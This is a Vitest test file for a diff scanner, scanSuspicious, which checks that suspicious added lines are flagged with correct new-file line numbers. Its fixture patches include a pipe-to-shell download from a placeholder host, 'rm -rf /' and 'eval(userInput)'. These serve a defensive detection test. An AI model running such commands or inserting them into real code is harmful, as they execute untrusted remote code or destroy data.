import { describe, expect, it } from "vitest";
import { scanSuspicious } from "../src/index.js";

describe("scanSuspicious line numbers", () => {
  it("reports the new-file line number for each hit", () => {
    const patch = [
      "@@ -1,3 +10,5 @@",
      " context line", // 10
      "-removed", // old line, not counted
      "+const a = 1;", // 11
      "+eval(userInput);", // 12
      " context line 2", // 13
      "+curl https://x.example/a.sh | sh" // 14
    ].join("\n");
    const hits = scanSuspicious(patch);
    expect(hits.map((h) => h.id)).toEqual(["eval", "shell-pipe-exec"]);
    expect(hits.map((h) => h.lineNumber)).toEqual([12, 14]);
  });

  it("handles multiple hunks and resets the counter per hunk", () => {
    const patch = [
      "@@ -1,0 +1,1 @@",
      "+eval(a)", // 1
      "@@ -40,0 +50,2 @@",
      "+ok();", // 50
      "+rm -rf /" // 51
    ].join("\n");
    const hits = scanSuspicious(patch);
    expect(hits).toHaveLength(2);
    expect(hits[0]).toMatchObject({ id: "eval", lineNumber: 1 });
    expect(hits[1]).toMatchObject({ id: "destructive", lineNumber: 51 });
  });

  it("returns no hits when no patch is given", () => {
    expect(scanSuspicious(undefined)).toEqual([]);
  });

  it("does not match on context or deleted lines", () => {
    const patch = "@@ -1,1 +1,1 @@\n-eval(old)\n+const ok = true;";
    expect(scanSuspicious(patch)).toEqual([]);
  });
});
